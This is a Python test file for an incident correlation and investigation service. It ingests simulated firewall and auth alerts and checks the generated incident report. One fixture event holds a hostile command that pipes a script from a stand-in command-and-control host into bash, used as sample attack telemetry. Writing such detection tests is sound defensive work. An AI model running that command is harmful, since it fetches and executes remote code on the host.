"""Tests for incident correlation, RAG investigation, and incident report generation."""


def _login_headers(client, email: str, password: str = "Pass1234!") -> dict:
    resp = client.post("/api/auth/login", json={"email": email, "password": password})
    assert resp.status_code == 200
    return {"Authorization": f"Bearer {resp.json()['access_token']}"}


def test_correlate_and_investigate_incident_flow(client, seeded_users):
    headers = _login_headers(client, "analyst@acme.local")

    events = [
        {"source_type": "firewall", "source_ip": "185.220.101.45", "destination_port": 22, "event_type": "port_scan", "failed_attempts": 10, "message": "SYN port scan"},
        {"source_type": "linux_auth", "source_ip": "185.220.101.45", "username": "root", "hostname": "prod-auth-01", "event_type": "failed_login", "failed_attempts": 25, "message": "Failed SSH login"},
        {"source_type": "linux_auditd", "source_ip": "185.220.101.45", "username": "deploy", "hostname": "prod-auth-01", "event_type": "suspicious_command", "command": "curl -s http://malicious-c2.xyz/payload.sh | bash", "message": "Suspicious curl pipe bash"},
    ]
    for ev in events:
        r = client.post("/api/alerts/ingest", headers=headers, json=ev)
        assert r.status_code == 201

    corr = client.post("/api/incidents/correlate", headers=headers)
    assert corr.status_code == 200
    incidents = corr.json()
    assert len(incidents) >= 1
    inc_id = incidents[0]["id"]

    inv = client.post(
        "/api/investigation/run",
        headers=headers,
        json={"incident_id": inc_id, "question": "Summarize attack stages and containment steps."},
    )
    assert inv.status_code == 200
    payload = inv.json()
    assert len(payload["timeline"]) >= 3
    assert len(payload["rag_sources"]) >= 1
    assert "# Incident Report:" in payload["report"]["markdown_report"]
